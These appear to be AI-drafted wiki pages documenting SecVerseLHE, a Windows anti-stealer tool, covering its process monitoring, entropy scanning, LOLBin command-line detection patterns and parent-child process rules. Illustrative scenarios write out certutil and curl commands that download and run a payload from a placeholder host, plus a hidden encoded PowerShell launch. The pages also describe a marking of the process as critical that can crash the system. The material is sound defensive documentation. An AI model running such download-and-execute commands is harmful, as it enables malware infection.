SecVerseLHE: Internal Architecture & Detection Logic

```markdown
# SecVerseLHE – How It Works (Architecture & Internals)

This page explains how SecVerseLHE operates internally: which components exist and how they interact when a suspicious process or file appears on your system.

---

## Core Components

### 1. Process Monitor

The **ProcessMonitor** is the central entry point for new processes:

```csharp
if (pid == _myPid) return;
string path = PathResolver.GetPathFromPid(pid);
if (string.IsNullOrEmpty(path)) return;
if (_heuristics.IsTrusted(path)) return;
if (riskAssessmentEnabled) SuspiciousFileScanner.StartTry(path, _ui);
if (_heuristics.IsThreat(path)) NeutralizeThreat(pid, path);
```

Processing flow:

1. Ignore the SecVerseLHE process itself.
2. Resolve the executable path for the new process.
3. Ask **Heuristics** if the binary is **trusted**:
   - if yes → allow silently.
4. Optionally send the file to **SuspiciousFileScanner** for a deeper risk assessment.
5. Ask **Heuristics** if the binary is a **threat**:
   - if yes → call `NeutralizeThreat`.

---

### 2. Enforcer (Neutralize Threats)

The **Enforcer** is responsible for **stopping** and **quarantining** malicious processes:

```csharp
public static void Neutralize(Process p, string path, UI.TrayManager ui)
{
    try
    {
        p.Kill();
        ui.ShowAlert("Enforcer Info", $"Process Killed: {p.ProcessName}");

        if (File.Exists(path))
        {
            string quarantinePath = path + ".SecVersBlocked";
            if (!File.Exists(quarantinePath))
            {
                File.Move(path, quarantinePath);
                File.SetAttributes(quarantinePath, FileAttributes.Compressed);
            }
        }
    }
    catch { }
}
```

What it does:

- Kills the offending process.
- Renames the executable to `originalname.exe.SecVersBlocked`.
- Compresses the quarantined file to make it less attractive for attackers.
- Notifies the user through the tray UI.

---

### 3. Heuristics

The **Heuristics** module decides if a binary is:

- **Trusted** (e.g. signed by a known vendor, system component).
- **Suspicious / Threat** (e.g. unsigned, in risky locations, weird metadata).

Key ideas:

- Maintains a list of **risky paths**:
  - Downloads
  - Temp folders
  - User profile sub‑directories
  - Startup / Run locations
- Maintains a **whitelist** for known safe exceptions.
- Uses metadata via `FileVersionInfo`:
  - `ProductName`
  - `CompanyName`
- Integrates with `TrustHelper` for publisher checking.
- Checks for a **valid Authenticode signature** where applicable:
  - For interpreters like Java, it deliberately does **not** auto‑trust just because they are signed.

If enough red flags are present (location + signature state + metadata), `IsThreat(path)` returns `true` and the process is neutralized.

---

### 4. TrustHelper (Trusted Publishers)

**TrustHelper** defines a large static list of **trusted publishers**:

- Operating system and platform vendors (Microsoft, Apple, etc.)
- Major hardware manufacturers (Intel, NVIDIA, AMD, Realtek, OEMs)
- Known software vendors, game platforms, developer tools
- Virtualization, cloud, and database vendors

Logic:

- Compare the certificate subject or company against the trusted list.
- Only treat a binary as “trusted” when it has:
  - a valid Authenticode signature,
  - issued to one of the known publishers.

This significantly reduces the chance that a random unsigned executable in `Downloads` is mis‑classified as safe.

---

### 5. SuspiciousFileScanner

The **SuspiciousFileScanner** performs static, local analysis of a file:

1. **Sampling**  
   Reads up to **2 MB** of the file:

   ```csharp
   data = ReadSample(filePath, 2 * 1024 * 1024);
   ```

   - If the file cannot be read → considered *not suspicious* to avoid breaking workflows.
   - If empty → also treated as not suspicious.

2. **Entropy Calculation**  

   ```csharp
   result.Entropy = CalculateEntropy(data);
   if (result.Entropy > 7.2)
   {
       result.LooksPackedOrEncrypted = true;
       result.Score += 2;
       reasons.Add("High entropy (looks packed/encrypted/obfuscated).");
   }
   ```

   - Uses Shannon entropy (0–8).
   - High entropy (> 7.2) suggests:
     - packers,
     - encryption,
     - heavy obfuscation.

3. **String Analysis**  

   - Extracts strings from the sample.
   - Computes basic statistics (count, average length).
   - Searches for **indicators of droppers / stealers / obfuscators**, e.g.:
     - patterns for writing or loading executables,
     - custom XOR / encryption loops,
     - suspicious API usage in source‑like content.

4. **Scoring and Result**  

   - Combines entropy and string indicators into:
     - `Score` (integer),
     - `IsSuspicious` (bool),
     - `LooksPackedOrEncrypted`,
     - `LooksLikeDropper`,
     - `Reasons[]` (text reasons).
   - If `IsSuspicious` is `true` and the file is not globally whitelisted:
     - Sends a tray notification,
     - Opens a popup dialog with options:
       - Open location,
       - Delete file,
       - Ignore.

5. **User Action Handling**

   - **Open location (Yes)**: opens Explorer at the file.
   - **Delete (No)**: tries to delete, then shows “File deleted” or “Delete failed”.
   - **Ignore (Cancel)**: marks as ignored; shows a small “Ignored” toast.

All UI errors are swallowed so that protection continues running.

---

### 6. IntercepterGuard (Interpreter & LOLBin Guard)

**IntercepterGuard** uses WMI to watch process creation events for specific binaries:

- `python.exe`, `pythonw.exe`
- `java.exe`, `javaw.exe`
- `node.exe`
- `cmd.exe`
- `powershell.exe`, `pwsh.exe`
- `wscript.exe`, `cscript.exe`
- `mshta.exe`
- `curl.exe`, `wget.exe`
- `bitsadmin.exe`, `certutil.exe`

For each such process, it:

1. Reads the **command line** via WMI.
2. Checks for obfuscation indicators:

   ```csharp
   return cmd.Contains(" -enc ") ||
          cmd.Contains(" -encodedcommand ") ||
          cmd.Contains("%00") ||
          cmd.Contains("\\u") ||
          cmd.Contains("\\x") ||
          cmd.Contains("--startup") ||
          (cmd.Contains(" -windowstyle hidden") && !cmd.Contains("system32"));
   ```

3. Optionally evaluates a **whitelist** of allowed scripts / parameters.
4. If classified as suspicious, it kills the process and informs the user.

This is especially useful against PowerShell and script‑based stealers.

---

### 7. ProcessGenealogy (Parent–Child Relationships)

**ProcessGenealogy** focuses on **which process spawns which**.  
It tracks suspicious parent–child combinations based on name patterns, such as:

- Office / PDF applications starting:
  - `powershell.exe`
  - `wscript.exe`
  - `cmd.exe`
- Browsers starting:
  - arbitrary unsigned binaries in temp directories,
  - command shells without user interaction.

If a parent → child chain matches a rule:

- The child is killed.
- Optionally, the parent is also killed:

  ```csharp
  try { parent.Kill(); }
  catch { }

  _ui.ShowAlert("Security Alert",
      $"Blocked suspicious activity: {parentName} tried to start {childName}.");
  ```

- A tray alert explains what was blocked.

---

### 8. BsodProtection (Optional Self‑Protection)

**BsodProtection** can mark the SecVerseLHE process as “critical” using a native `ntdll.dll` call:

```csharp
Process.EnterDebugMode();
RtlSetProcessIsCritical(enable, null, false);
```

- When enabled, terminating the protected process can lead to a system bugcheck (BSOD).
- This is an advanced feature, intended only for power users who understand the risks.
- It makes forced termination by malware more difficult, but can also impact system stability if misused.

---

## Data Flow Summary

1. New process starts → **ProcessMonitor** intercepts (`pid`, `path`).
2. **Heuristics**:
   - Trusted? → allow.
   - Non‑trusted?
     - Optionally send to **SuspiciousFileScanner**.
     - If `IsThreat` → call **Enforcer**.
3. In parallel:
   - **IntercepterGuard** inspects interpreters / LOLBins.
   - **ProcessGenealogy** inspects parent–child relationships.
4. **Enforcer**:
   - Kills process.
   - Quarantines executable.
   - Notifies user via **TrayManager**.
5. Optional:
   - **BsodProtection** makes the protection process harder to kill.

This multi‑layer approach ensures that even when one layer misses a pattern, others can still block or at least make the attack noisy and visible.
```

---

## Page 3 – SecVerseLHE: Practical Examples & Usage Scenarios

```markdown
# SecVerseLHE – Examples, Scenarios & Best Practices

This page walks through realistic scenarios to show how SecVerseLHE behaves and how you, as a user, should react.

---

## Example 1 – Malicious Stealer in Downloads

**Scenario**

You download a file called `invoice_viewer.exe` from an unknown source and run it. The binary:

- is located in your `Downloads` folder,
- is unsigned,
- contains a packed or encrypted payload.

**What happens**

1. **ProcessMonitor** detects the new process and resolves its path (`C:\Users\You\Downloads\invoice_viewer.exe`).
2. **Heuristics** sees that:
   - the file is in a **risky path**,
   - it is **unsigned** and not on any whitelist.
3. If risk assessment is enabled, the executable is sent to **SuspiciousFileScanner**:
   - entropy is high (> 7.2),
   - string analysis finds patterns typical for droppers or stealers.
4. SuspiciousFileScanner marks the file as `IsSuspicious = true` and sets a high score.
5. Heuristics classifies it as a **threat**.
6. **Enforcer** is called:
   - kills the process,
   - renames the file to `invoice_viewer.exe.SecVersBlocked`,
   - compresses the quarantined file.
7. You receive a tray alert:
   - “Process Killed: invoice_viewer”
   - and the file disappears from its original name in `Downloads`.

**What you should do**

- Do **not** try to run the blocked file again.
- Optionally submit it to a proper AV vendor or sandbox if you want deeper analysis.
- If you are very sure it was a false positive, only restore it if you fully trust the source.

---

## Example 2 – PowerShell Stealer with Encoded Command

**Scenario**

A cracked game you downloaded drops a script which secretly starts:

```powershell
powershell.exe -windowstyle hidden -enc <very-long-base64>
```

**What happens**

1. **IntercepterGuard** sees a new process: `powershell.exe`.
2. It reads the command line:
   - finds `-enc` / `-encodedcommand`,
   - sees `-windowstyle hidden`,
   - and notices it is not coming from a regular system path.
3. `IsObfuscated()` returns `true`.
4. IntercepterGuard kills this PowerShell process and sends a tray notification about blocked suspicious PowerShell activity.
5. In parallel, **ProcessGenealogy** can notice that this PowerShell was spawned by the cracked game launcher:
   - Recognizes this pattern as dangerous.
   - Can kill the parent process as well.
   - Notifies you that “XYZ.exe tried to start powershell.exe and was blocked.”

**What you should do**

- Assume the cracked game is **malicious**.
- Delete the entire game folder.
- Consider scanning your system with a full AV/EDR solution and changing passwords if you suspect a stealer was active before.

---

## Example 3 – Suspicious File That You Can Manually Inspect

**Scenario**

You receive an internal tool `report_tool.exe` from a colleague via USB. It is:

- unsigned,
- built with a packer to reduce size,
- located in `C:\Users\You\Desktop`.

**What happens**

1. You start `report_tool.exe`.
2. **ProcessMonitor** detects the process.
3. **SuspiciousFileScanner** calculates high entropy and finds patterns often seen in packed tools.
4. Rather than automatically killing it, SecVerseLHE:
   - shows a **“Suspicious file detected”** notification,
   - opens a popup that says:
     - high entropy (packed/obfuscated),
     - located in a user folder,
     - not signed.
5. The popup asks:
   - **Yes** → open file location in Explorer,
   - **No** → delete file,
   - **Cancel** → ignore for now.

**What you should do**

- If you know the tool and trust the developer:
  - open location, run additional checks (e.g. hash, send to VirusTotal from a safe environment),
  - only then decide whether to keep or delete.
- If in doubt, **do not** choose “Ignore” just to get rid of the warning.
- Prefer “Delete” if you cannot verify the source.

---

## Example 4 – Benign Interpreter Usage

**Scenario**

You are a developer using:

- `python.exe myscript.py`,
- `node.exe devserver.js`,
- and some PowerShell build scripts.

Your scripts:

- have no obfuscation,
- do not use `-enc` or `-encodedcommand`,
- are launched from normal dev folders.

**What happens**

- **IntercepterGuard** still sees these processes but:
  - command lines do not contain high‑risk flags or obfuscation,
  - they likely run from trusted or at least non‑high‑risk paths.
- **Heuristics** may initially treat them as unknown but:
  - if properly signed or from a trusted vendor, they are logged as trusted,
  - even when unsigned, their normal use without suspicious arguments will not be flagged.
- You can continue to work normally, with minimal or no alerts.

**Best practices**

- Keep your dev tools updated and from official sources.
- If you build your own internal tools, consider code signing them to avoid unnecessary warnings.
- Avoid “fancy obfuscation” in normal admin/dev scripts unless there is a real need.

---

## Example 5 – Stealer via LOLBins (curl / certutil)

**Scenario**

A malicious script executed earlier on your system tries to download and run a second‑stage payload using:

```cmd
certutil -urlcache -split -f http://malicious.example/payload.exe payload.exe
payload.exe
```

or

```cmd
curl http://malicious.example/payload.exe -o payload.exe
start payload.exe
```

**What happens**

1. **IntercepterGuard** detects new instances of:
   - `certutil.exe`,
   - `curl.exe`.
2. It inspects their command lines:
   - sees usage patterns typical for downloading executables.
3. Depending on your configuration and heuristics rules:
   - these processes may be blocked,
   - or at least heavily scrutinized by **SuspiciousFileScanner** once `payload.exe` starts.
4. If the downloaded `payload.exe` is a stealer:
   - it appears in a risky folder,
   - is unsigned,
   - high entropy and suspicious strings → flagged and neutralized.

**What you should do**

- Treat such blocks as **serious warnings**.
- Investigate which script or application spawned these LOLBins.
- Consider rolling back to a previous system state or restoring from a clean backup.

---

## General Best Practices When Using SecVerseLHE

- **Keep it as an extra layer, not your only defense.**
- **Do not whitelist blindly.**  
  Only add exceptions for binaries or paths you really control and trust.
- **Read the reasons in suspicious file popups.**  
  High entropy + risky path + unknown signer is usually a bad sign.
- **If you see repeated alerts from the same file**, assume compromise and:
  - remove the source of the file,
  - scan with a full AV/EDR,
  - change passwords if any sensitive data might have been exposed.
- **Regularly back up your data** so that you can afford to be conservative and delete questionable files without fear.

SecVerseLHE aims to make typical stealer and dropper behavior more visible and harder to execute silently – especially in environments where the built‑in or external antivirus is weak, disabled, or misconfigured.
```

---

If you want, I can add an extra wiki page specifically about **configuration / tuning / for developers** (how to extend the trusted publisher list, adjust risky paths, or tweak heuristics) based on your code structure.